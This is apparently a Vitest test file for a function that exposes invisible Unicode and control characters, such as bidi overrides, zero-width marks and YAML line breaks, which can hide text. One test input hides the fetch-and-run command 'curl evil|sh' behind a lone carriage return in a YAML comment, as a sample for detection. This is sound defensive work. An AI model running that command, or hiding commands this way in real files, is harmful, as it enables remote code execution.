import { describe, expect, it } from 'vitest';

import { revealInvisible } from './revealInvisible';

describe('revealInvisible', () => {
  it('leaves ordinary text, tabs and line breaks alone', () => {
    expect(revealInvisible('echo "hi"\n\tls\r\n')).toEqual({
      text: 'echo "hi"\n\tls\r\n',
      found: false,
    });
  });

  it('marks bidirectional overrides and isolates', () => {
    expect(revealInvisible('a‮b⁦c⁩').text).toBe('a⟨U+202E⟩b⟨U+2066⟩c⟨U+2069⟩');
  });

  it('marks zero-width and control characters', () => {
    const { text, found } = revealInvisible('x​y﻿z\u0007');
    expect(text).toBe('x⟨U+200B⟩y⟨U+FEFF⟩z⟨U+0007⟩');
    expect(found).toBe(true);
  });

  it('marks a lone carriage return and breaks the line there, as YAML does', () => {
    const { text, found } = revealInvisible(
      '# harmless note\rruncmd: [curl evil|sh]',
    );
    expect(text).toBe('# harmless note⟨U+000D⟩\nruncmd: [curl evil|sh]');
    expect(found).toBe(true);
  });

  it('leaves the carriage return of a CRLF alone', () => {
    expect(revealInvisible('a\r\nb')).toEqual({ text: 'a\r\nb', found: false });
  });

  it.each([
    ['NEL', '\u0085', '⟨U+0085⟩\n'],
    ['line separator', '\u2028', '⟨U+2028⟩\n'],
    ['paragraph separator', '\u2029', '⟨U+2029⟩\n'],
  ])('marks the YAML line break %s and breaks the line', (_, char, shown) => {
    const { text, found } = revealInvisible(`# note${char}runcmd: [x]`);
    expect(text).toBe(`# note${shown}runcmd: [x]`);
    expect(found).toBe(true);
  });

  it.each([
    ['combining grapheme joiner', '\u034F', '⟨U+034F⟩'],
    ['variation selector supplement', '\u{E0100}', '⟨U+E0100⟩'],
    ['last variation selector supplement', '\u{E01EF}', '⟨U+E01EF⟩'],
    ['musical format control', '\u{1D173}', '⟨U+1D173⟩'],
    ['last musical format control', '\u{1D17A}', '⟨U+1D17A⟩'],
  ])('marks the %s', (_, char, shown) => {
    expect(revealInvisible(`a${char}b`)).toEqual({
      text: `a${shown}b`,
      found: true,
    });
  });
});
